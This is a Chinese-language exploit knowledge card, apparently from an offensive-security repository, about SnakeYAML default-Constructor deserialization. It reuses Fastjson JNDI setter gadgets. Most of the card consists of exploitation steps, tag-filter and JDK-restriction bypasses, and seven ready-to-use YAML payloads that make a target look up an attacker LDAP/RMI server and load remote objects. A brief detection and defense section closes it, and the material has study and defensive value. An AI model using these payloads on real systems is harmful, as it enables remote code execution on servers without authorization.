---
id: web-java-deser-snakeyaml-jndi-setter-gadget-inventory
title: SnakeYAML 默认 Constructor 复用 Fastjson JNDI gadget：!!类 {属性} 触发 setter 的六类 lookup 链清单
type: scenario
domain: web
path: web/java/deserialization
technique: snakeyaml-jndi-setter-gadget-inventory
aliases:
- SnakeYAML JNDI gadget
- SnakeYAML 复用 fastjson 链
- YAML setter 注入 JNDI
- JdbcRowSetImpl YAML payload
- JndiDataSourceFactory YAML
- ConfigurationMap JNDIConfiguration YAML
tags:
- java
- snakeyaml
- deserialization
- jndi
- fastjson
- gadget
- setter
- ldap
- rmi
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V788
  verified_at: '2026-11-14T22:26:16+08:00'
  notes: 已对照原文与图15-22逐链核对：15/16 c3p0 JndiRefForwardingDataSource→C3P0ImplUtils.dereference→InitialContext.lookup；17 OracleJDBCRowSet.getConnection→lookup(getDataSourceName)；18 JndiDataSourceFactory.setProperties→lookup(DATA_SOURCE)；19 SimpleJndiBeanFactory.getBean isSingleton→doGetSingleton/lookup；20 BadAttributeValueExpException 构造器 val.toString()；21 ReadOnlyBinding.resolve→NamingManager.getObjectInstance；22 getObjectFactoryFromReference 先 helper.loadClass 再 codebase 加载。已修正两处细节：原理段『六类可用链』实际列7条→改为六类 lookup 链与一类 Reference 链（共七类）；PropertyPathFactoryBean 链中 SimpleJndiBeanFactory.setBean 按截图19更正为 getBean（该类无 setBean 方法，原文表述有误；setBeanFactory 是否直接调用 getBean 未独立验证）。dedup_review 成立：与 fastjson JdbcRowSetImpl/thirdparty JNDI/C3P0、Hessian JNDI 清单卡为同一批 setter gadget、不同入口（YAML !!标签解析期 setter），非同一条利用链，保留并列；与既有 snakeyaml-loadas 产品卡区别为黑名单绕过+不出网 XML 链场景。未验证点：各 payload 未在本机复跑，原文为 PoC 与栈/源码截图验证；原文未标注 SnakeYAML 受影响版本，affected_versions 留空；frontmatter 无 sources/source_url。
---

## 一句话结论

SnakeYAML 默认 Constructor 遇到 `!!类名 {属性: 值}` 会实例化该类并调用对应 setter，因此 fastjson AutoType 常用的 JNDI gadget 可原样改写成 YAML payload：`JdbcRowSetImpl`、`OracleJDBCRowSet`、`JndiDataSourceFactory`、`PropertyPathFactoryBean`+`SimpleJndiBeanFactory`、`ConfigurationMap`+`JNDIConfiguration`、c3p0 `JndiRefForwardingDataSource` 等，`Yaml.load` 解析阶段即触发 `InitialContext.lookup` 或 `NamingManager.getObjectInstance` 加载远程对象。

## 原理

- SnakeYAML `{k: v}` 映射配合类标签时：先无参实例化目标类，再根据 key 调用同名 setter（不存在的属性有 setter 也会被调用；public 字段走反射赋值）。因此任何「setter 内做危险操作」的 bean 都是 YAML 的 gadget。
- 六类 lookup 链与一类 Reference 链（共七类，依赖在 classpath 时）：
  1. `com.sun.rowset.JdbcRowSetImpl`：`setAutoCommit` → `connect` → `InitialContext.lookup(dataSourceName)`；需同时设置 `dataSourceName` 与 `autoCommit: "true"`。
  2. `oracle.jdbc.rowset.OracleJDBCRowSet`：`setCommand` → `getConnection` → lookup(`dataSourceName`)；`command` 用于触发 setter。
  3. `org.apache.ibatis.datasource.jndi.JndiDataSourceFactory`：`setProperties` → `lookup(properties.data_source)`；properties 为 map，key `data_source`。
  4. `org.springframework.beans.factory.config.PropertyPathFactoryBean`：`setBeanFactory` → `SimpleJndiBeanFactory.getBean` → lookup(`targetBeanName`)；`if (isSingleton(name))` 检查需通过 `shareableResources` 预置同名资源绕过。
  5. `org.apache.xbean.naming.context.ContextUtil$ReadOnlyBinding`：配合 `BadAttributeValueExpException`，其构造器对非 String 参数调用 `toString()` → `Binding.toString` → `ReadOnlyBinding.getObject` → `resolve` → `NamingManager.getObjectInstance` → `getObjectFactoryFromReference`；`trustURLCodebase=false` 时仍可寻找本地 ObjectFactory 绕过。
  6. `org.apache.commons.configuration.ConfigurationMap` + `JNDIConfiguration`：SnakeYAML `constructMapping2ndStep` 调用 `AbstractMap.hashCode` → `JNDIConfiguration.getKeys` → `getBaseContext` → `InitialContext.lookup(prefix)`。
  7. c3p0 `JndiRefForwardingDataSource`：`setLoginTimeout` → `inner()` → `dereference()` → `lookup(jndiName)`（与 fastjson 的 JndiRefConnectionPoolDataSource 链同属一个 sink 家族）。
- 与 fastjson 的差别只在入口：fastjson 需要 AutoType/期望类绕过才能实例化这些类；SnakeYAML 默认 Constructor 直接按 `!!` 标签实例化，缺点是很多环境下 `!!` 会被过滤（可用全写标签 `!<tag:yaml.org,2002:类名>` 或 `%TAG` 绕过）。
- JNDI 最终危害受 JDK 版本约束：JDK 8u191+ 默认限制 LDAP 远程 codebase、RMI 远程类加载受 `trustURLCodebase` 属性限制，高版本需改用本地 ObjectFactory/BeanFactory（如 Tomcat BeanFactory + EL）等绕过。

## 触发条件

- 应用把不可信 YAML 交给 SnakeYAML 默认 Constructor（`new Yaml().load(...)`），未使用 `SafeConstructor`/类型白名单。
- 对应 gadget 类与依赖在目标 classpath（JDK 自带 `com.sun.rowset.JdbcRowSetImpl`、Oracle 驱动、MyBatis、Spring、xbean-naming、commons-configuration、c3p0 等按需）。
- 目标可出网访问攻击者 LDAP/RMI 服务，或存在本地 JNDI 工厂 gadget；JDK 未完全阻断对应远程加载。
- `!!` 未被过滤，或可用 `!<tag:yaml.org,2002:...>`/`%TAG` 等价写法绕过。

## 利用步骤

1. 用类探测确认 SnakeYAML 默认 Constructor 与目标依赖（见 [[web-java-deser-snakeyaml-class-probing-dns-oob]]）。
2. 按 classpath 选择 gadget：JDK 自带首选 JdbcRowSetImpl；有 MyBatis/Spring/xbean/commons-configuration/c3p0 则对应替换。
3. 启动恶意 LDAP/RMI 服务（或本地工厂 payload）。
4. 构造 `!!类 {属性: 值}` YAML 并提交到 `Yaml.load` 入口，观察目标对 LDAP/RMI 的连接与后续利用行为。
5. 高版本 JDK 失败时改用本地工厂类（BeanFactory/EL 等）或换 gadget。

## PoC

```yaml
# JdbcRowSetImpl：setAutoCommit → connect → lookup
!!com.sun.rowset.JdbcRowSetImpl {dataSourceName: "ldap://127.0.0.1:8888/EvilObject", autoCommit: "true"}
```

```yaml
# OracleJDBCRowSet：setCommand → getConnection → lookup
!!oracle.jdbc.rowset.OracleJDBCRowSet {dataSourceName: "ldap://localhost:9999/Evil", command: "a"}
```

```yaml
# MyBatis JndiDataSourceFactory：setProperties → lookup(data_source)
!!org.apache.ibatis.datasource.jndi.JndiDataSourceFactory {properties: {data_source: "ldap://127.0.0.1:9999/Evil"}}
```

```yaml
# Spring PropertyPathFactoryBean：shareableResources 绕过 isSingleton 检查
!!org.springframework.beans.factory.config.PropertyPathFactoryBean {targetBeanName: "ldap://127.0.0.1:9999/Evil", propertyPath: "xxx", beanFactory: !!org.springframework.jndi.support.SimpleJndiBeanFactory {shareableResources: ["ldap://127.0.0.1:1099/Exploit"]}}
```

```yaml
# xbean ReadOnlyBinding + BadAttributeValueExpException 构造器 toString → NamingManager.getObjectInstance
!!javax.management.BadAttributeValueExpException [!!org.apache.xbean.naming.context.ContextUtil$ReadOnlyBinding ["foo", !!javax.naming.Reference ["foo", "Evil", "http://127.0.0.1/"], !!org.apache.xbean.naming.context.WritableContext []]]
```

```yaml
# commons-configuration ConfigurationMap：AbstractMap.hashCode → JNDIConfiguration.getKeys → lookup
!!org.apache.commons.configuration.ConfigurationMap [!!org.apache.commons.configuration.JNDIConfiguration [!!javax.naming.InitialContext [], "ldap://127.0.0.1:9999/Evil"]]: 1
```

```yaml
# c3p0 JndiRefForwardingDataSource：setLoginTimeout → inner → dereference → lookup
!!com.mchange.v2.c3p0.JndiRefForwardingDataSource {jndiName: "ldap://127.0.0.1:8888/EvilObject", loginTimeout: "0"}
```

```text
# 预期：Yaml.load 解析期触发目标向 attacker LDAP/RMI 服务连接并加载远程对象
```

## 变体与关联

- 变体：同一组 gadget 在 fastjson `@type`、Jackson 多态、Hessian 等入口下的版本分别见对应卡；本卡的可复用点是「YAML setter 触发」这一层与 payload 形状。
- 变体：`!!` 被过滤时用全写标签或 `%TAG` 声明，见 [[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]；c3p0 `userOverridesAsString` 二次反序列化也在该卡。
- 关联：[[web-java-deser-fastjson-jdbc-rowset]]、[[web-java-deser-fastjson-thirdparty-jndi-factory-blacklist-gap]]、[[web-java-deser-fastjson-c3p0-jndiref-jndi]]、[[web-java-deser-hessian-jndi-outbound-chains]]（同 gadget 不同入口）、[[web-java-deser-snakeyaml-class-probing-dns-oob]]（前置探测）。
- 边界：SafeConstructor/类型白名单、所需依赖缺失、JDK 完全阻断 JNDI 远程加载且无本地工厂时链断。

## 检测与防御

- 防御：`SafeConstructor`/显式类型白名单解析 YAML；禁止默认 Constructor 处理不可信输入。
- 防御：升级 JDK 并保持 JNDI 限制默认值；移除不必要依赖（c3p0、xbean-naming、commons-configuration、MyBatis 等非必需时）。
- 检测：YAML 输入中出现上述类名与 `ldap://`/`rmi://` 字样；`AbstractMap.hashCode`/`InitialContext.lookup`/`NamingManager.getObjectInstance` 调用栈；解析期对 LDAP/RMI 端口的异常外连。
